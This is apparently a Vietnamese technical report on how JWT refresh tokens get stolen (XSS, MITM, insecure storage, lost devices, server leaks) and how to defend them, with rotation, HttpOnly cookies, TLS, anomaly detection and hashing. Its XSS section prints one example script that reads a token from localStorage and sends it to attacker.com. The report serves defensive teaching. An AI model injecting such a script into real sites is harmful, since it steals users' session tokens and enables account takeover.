# PHẦN 1 - PHÂN TÍCH LOGIC

# 1. Tổng quan về Refresh Token và rủi ro bảo mật

Trong kiến trúc xác thực hiện đại sử dụng JWT, hệ thống thường triển khai:

- Access Token (thời gian sống ngắn).
- Refresh Token (thời gian sống dài).

Access Token được sử dụng để truy cập tài nguyên.

Refresh Token được sử dụng để yêu cầu cấp mới Access Token khi Access Token hết hạn.

Ưu điểm:

- Người dùng không phải đăng nhập liên tục.
- Cải thiện trải nghiệm sử dụng.

Tuy nhiên, Refresh Token lại trở thành mục tiêu tấn công rất hấp dẫn vì:

- Có thời gian sống dài.
- Có khả năng tạo Access Token mới nhiều lần.
- Có thể duy trì phiên đăng nhập trong thời gian dài.

Nếu Refresh Token bị đánh cắp, hậu quả thường nghiêm trọng hơn nhiều so với việc lộ Access Token.

---

# 2. Các kịch bản Refresh Token bị đánh cắp hoặc lạm dụng

## Kịch bản 1: Cross-Site Scripting (XSS)

### Mô tả

Ứng dụng tồn tại lỗ hổng XSS.

Ví dụ:

```html
<script>
fetch("https://attacker.com/steal", {
    method: "POST",
    body: localStorage.getItem("refreshToken")
});
</script>
```

Nếu Refresh Token được lưu trong:

```javascript
localStorage
```

hoặc:

```javascript
sessionStorage
```

mã JavaScript độc hại có thể đọc được token và gửi về máy chủ của kẻ tấn công.

---

### Hậu quả

Kẻ tấn công lấy được Refresh Token và sử dụng:

```http
POST /refresh-token
```

để liên tục tạo Access Token mới.

Người dùng hoàn toàn không nhận biết được việc tài khoản đang bị truy cập trái phép.

---

## Kịch bản 2: Man-in-the-Middle (MITM)

### Mô tả

Người dùng truy cập ứng dụng thông qua:

- WiFi công cộng.
- Mạng không an toàn.
- Kết nối không sử dụng HTTPS.

Kẻ tấn công đứng giữa quá trình truyền dữ liệu.

```text
User
   ↓
Attacker
   ↓
Server
```

Nếu Refresh Token được gửi dưới dạng plaintext hoặc qua kết nối không mã hóa:

```http
POST /refresh-token
```

token có thể bị đánh cắp.

---

### Hậu quả

Kẻ tấn công sở hữu Refresh Token hợp lệ và có thể:

- Tạo Access Token mới.
- Truy cập tài khoản.
- Duy trì quyền truy cập lâu dài.

---

## Kịch bản 3: Lưu trữ không an toàn trên Client

### Mô tả

Nhiều ứng dụng SPA lưu Refresh Token trong:

```javascript
localStorage
```

hoặc:

```javascript
sessionStorage
```

Ví dụ:

```javascript
localStorage.setItem(
    "refreshToken",
    token
);
```

---

### Rủi ro

Refresh Token có thể bị đánh cắp bởi:

- XSS.
- Browser Extension độc hại.
- Malware.
- Công cụ Developer Tools.
- Người dùng khác trên cùng máy tính.

---

### Hậu quả

Kẻ tấn công có thể sử dụng Refresh Token ngay cả khi:

```text
Access Token đã hết hạn.
```

---

## Kịch bản 4: Thiết bị bị mất hoặc bị đánh cắp

### Mô tả

Người dùng:

- Làm mất điện thoại.
- Bị đánh cắp laptop.
- Quên đăng xuất trên máy tính công cộng.

Refresh Token vẫn còn trong thiết bị.

---

### Hậu quả

Người nhặt được thiết bị có thể:

- Mở lại phiên đăng nhập.
- Tạo Access Token mới.
- Truy cập dữ liệu tài chính.

---

## Kịch bản 5: Rò rỉ từ phía Server

### Mô tả

Refresh Token được lưu trong database nhưng:

- Không mã hóa.
- Không hash.
- Log nhầm token.

Ví dụ:

```java
logger.info(refreshToken);
```

---

### Hậu quả

Khi database hoặc log bị lộ:

```text
Toàn bộ Refresh Token bị lộ.
```

Kẻ tấn công có thể chiếm quyền hàng loạt tài khoản.

---

# 3. Hậu quả khi Refresh Token bị lộ

## 3.1 Chiếm quyền truy cập dài hạn

Refresh Token thường có thời gian sống:

```text
7 ngày
30 ngày
60 ngày
```

Kẻ tấn công có thể liên tục thực hiện:

```http
POST /refresh-token
```

để nhận Access Token mới.

---

## 3.2 Vượt qua cơ chế hết hạn Access Token

Ngay cả khi:

```text
Access Token = 15 phút
```

Refresh Token vẫn giúp tạo mới Access Token không giới hạn trong thời gian còn hiệu lực.

---

## 3.3 Đánh cắp dữ liệu nhạy cảm

Trong hệ thống ngân hàng:

- Thông tin khách hàng.
- Lịch sử giao dịch.
- Số dư tài khoản.
- Dữ liệu định danh.

đều có thể bị truy cập.

---

## 3.4 Thực hiện giao dịch trái phép

Kẻ tấn công có thể:

- Chuyển tiền.
- Thanh toán hóa đơn.
- Thay đổi thông tin tài khoản.
- Kích hoạt các dịch vụ tài chính.

---

## 3.5 Duy trì truy cập bí mật

Do Refresh Token hợp lệ:

```text
Hệ thống rất khó phát hiện.
```

Người dùng vẫn sử dụng tài khoản bình thường trong khi tài khoản đang bị theo dõi hoặc khai thác.

---

# 4. Đánh giá cơ chế Revoke Token hiện tại

## Cơ chế phổ biến

Khi logout:

```java
deleteRefreshToken(token);
```

hoặc:

```java
revokeToken(token);
```

Refresh Token hiện tại bị xóa khỏi database.

---

## Ưu điểm

- Dễ triển khai.
- Hiệu quả với các trường hợp logout thông thường.
- Giảm nguy cơ sử dụng lại token cũ.

---

## Hạn chế 1: Thu hồi quá muộn

Kẻ tấn công có thể đã sử dụng token trước khi người dùng logout.

Ví dụ:

```text
08:00 Token bị đánh cắp
08:01 Attacker refresh token
09:00 User logout
```

Lúc này việc revoke token ban đầu không còn nhiều ý nghĩa.

---

## Hạn chế 2: Không xử lý Token Rotation

Nếu hệ thống cấp:

```text
Refresh Token A
```

Attacker dùng A để nhận:

```text
Refresh Token B
```

Người dùng revoke A.

Tuy nhiên:

```text
B vẫn hợp lệ.
```

Kẻ tấn công vẫn duy trì quyền truy cập.

---

## Hạn chế 3: Không phát hiện hành vi bất thường

Ví dụ:

```text
08:00 Việt Nam
08:02 Mỹ
```

Cùng sử dụng một Refresh Token.

Nhiều hệ thống hiện tại vẫn cho phép hoạt động.

---

## Hạn chế 4: Không quản lý theo thiết bị

Không biết token thuộc:

- Laptop.
- Điện thoại.
- Tablet.

Việc thu hồi chính xác rất khó khăn.

---

# 5. Đề xuất chiến lược bảo vệ nâng cao

# Chiến lược 1: Lưu trữ bằng HTTP-Only SameSite Cookie

## Không nên

```javascript
localStorage
sessionStorage
```

vì JavaScript có thể truy cập.

---

## Nên sử dụng

```http
Set-Cookie:
HttpOnly
Secure
SameSite=Strict
```

Ví dụ:

```http
Set-Cookie:
refreshToken=xyz;
HttpOnly;
Secure;
SameSite=Strict;
```

---

### Lợi ích

- JavaScript không đọc được token.
- Giảm nguy cơ XSS.
- Tăng độ an toàn khi lưu trữ.

---

# Chiến lược 2: Bảo vệ truyền tải bằng HTTPS/TLS

Toàn bộ API phải hoạt động trên:

```text
HTTPS
```

Không cho phép:

```text
HTTP
```

---

### Lợi ích

Ngăn chặn:

- Sniffing.
- MITM.
- Nghe lén dữ liệu.

Refresh Token luôn được mã hóa trong quá trình truyền tải.

---

# Chiến lược 3: Rotating Refresh Token

Đây là chiến lược quan trọng nhất.

---

## Cơ chế hoạt động

Ban đầu:

```text
Refresh Token A
```

Khi refresh:

```text
A → Access Token mới
A → Refresh Token B
```

Đồng thời:

```text
A bị vô hiệu hóa ngay lập tức
```

---

### Nếu attacker dùng lại A

Hệ thống phát hiện:

```text
Refresh Token đã bị sử dụng trước đó.
```

---

### Hành động

- Khóa phiên.
- Thu hồi toàn bộ token.
- Yêu cầu đăng nhập lại.

---

### Lợi ích

Ngăn chặn:

```text
Token Replay Attack
```

và giảm đáng kể rủi ro khi token bị đánh cắp.

---

# Chiến lược 4: Phát hiện hành vi bất thường

Theo dõi:

- IP Address.
- Device ID.
- User Agent.
- Vị trí địa lý.

Ví dụ:

```text
08:00 Hà Nội
08:03 New York
```

Không thể xảy ra về mặt vật lý.

---

### Hành động

- Yêu cầu xác thực lại.
- Khóa phiên.
- Gửi cảnh báo cho người dùng.

---

# Chiến lược 5: Quản lý Refresh Token theo thiết bị

Mỗi Refresh Token phải gắn với:

```java
deviceId
```

Ví dụ:

```text
iPhone
Laptop
Tablet
```

---

### Lợi ích

- Logout từng thiết bị.
- Logout tất cả thiết bị.
- Phát hiện thiết bị lạ.
- Thu hồi chính xác token bị nghi ngờ.

---

# Chiến lược 6: Hash Refresh Token trong Database

Không lưu token dạng plaintext.

Thay vì:

```text
refreshToken
```

Lưu:

```text
SHA-256(refreshToken)
```

---

### Lợi ích

Nếu database bị lộ:

```text
Attacker không thể sử dụng trực tiếp token.
```

---

# 6. Kết luận

Refresh Token là thành phần có giá trị bảo mật rất cao vì nó cho phép tạo mới Access Token và duy trì phiên đăng nhập dài hạn. Các nguy cơ phổ biến bao gồm XSS, MITM, lưu trữ không an toàn trên client, thiết bị bị đánh cắp và rò rỉ dữ liệu từ phía server. Nếu Refresh Token bị lộ, kẻ tấn công có thể duy trì quyền truy cập lâu dài, đánh cắp dữ liệu tài chính và thực hiện các giao dịch trái phép.

Cơ chế Revoke Token truyền thống chỉ giải quyết được một phần vấn đề và còn tồn tại nhiều hạn chế trong các tình huống tấn công hiện đại. Để bảo vệ hiệu quả Refresh Token trong môi trường sản phẩm thực tế, cần kết hợp nhiều lớp phòng thủ như HTTP-Only SameSite Cookies, HTTPS/TLS, Rotating Refresh Token, giám sát hành vi bất thường, quản lý theo Device ID và hash Refresh Token trong cơ sở dữ liệu. Đây là hướng tiếp cận toàn diện giúp giảm thiểu tối đa rủi ro bảo mật đồng thời vẫn duy trì trải nghiệm người dùng tốt.